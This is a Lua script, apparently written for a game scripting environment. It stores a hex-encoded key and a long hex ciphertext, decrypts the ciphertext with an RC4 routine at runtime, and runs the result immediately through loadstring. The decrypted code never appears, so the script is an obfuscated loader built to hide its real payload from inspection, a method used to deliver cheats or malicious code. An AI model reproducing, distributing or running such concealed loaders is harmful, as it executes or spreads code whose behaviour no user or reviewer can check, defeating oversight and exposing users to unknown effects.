--[[ ⚓ El Capitan on top ]]
local k="f4e4a647f4ac3f5c243cae6be60c4cb3d0dc7f75365f30881485a941c25633b1"
local d="df953727b0c5e836cb09e55fb011a31f9fb0377bd195281d0fa00af7c60ae5e0bf912a92a81d3c9d404d2d78e9fbf14d177c93cf4faf57888d2800cbee2dda6446b3806a083b6623e799c46993be4f20e8b7f786ed6caa8e4da0d2af09a3e39f4e3878fc0b5efcd8d1c41011b18c2e41dbe9d039070808986b7d07d39cb50b7ae6d7d43a17254266f162f9c75dc72d0976f82c1e2e191136b4a57c93ded0013272ebba1bc0da8e5ab2020ff8c26e09c16491f21e995b41a7264696bde5c077057c731567a3b1bbbef6162023726def46e88cda5b25b5e4b40691400236dd03e50bc69e28fd23a0ffa8cf40fa90a7924a6c5075d1c5310c362ebe2bfc9c49582b00ec2aafba3c726aea3a7877d8c43ebb655157ac3878dc2e31dc3d1d4f887990b609815eeb6e569ca7aa07507f4f03aabee82816b7c2b5e0eaf8cc399282472406e0264ce54920076a54681fa514e0cad30d7e24c85372953f56b3db7f7893e11c70848176ae8eee4f6fd7b769ef2bc7877dfcb3a0543f84c0ff7b0ddc585354eb9d5f0526830e591bc0ca788fdc3e1d72f60ef8dade3e734375bb6bc13bd1d0b835e2bd1bdf8af0a95c9fb75ce441fbeb0ac1ea0613752c997e2080f0caadc9d78e6e94152212c3a80c77e386f4162e3f4586bfbca738caa45f3ba2bbb11b1c460fc0"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
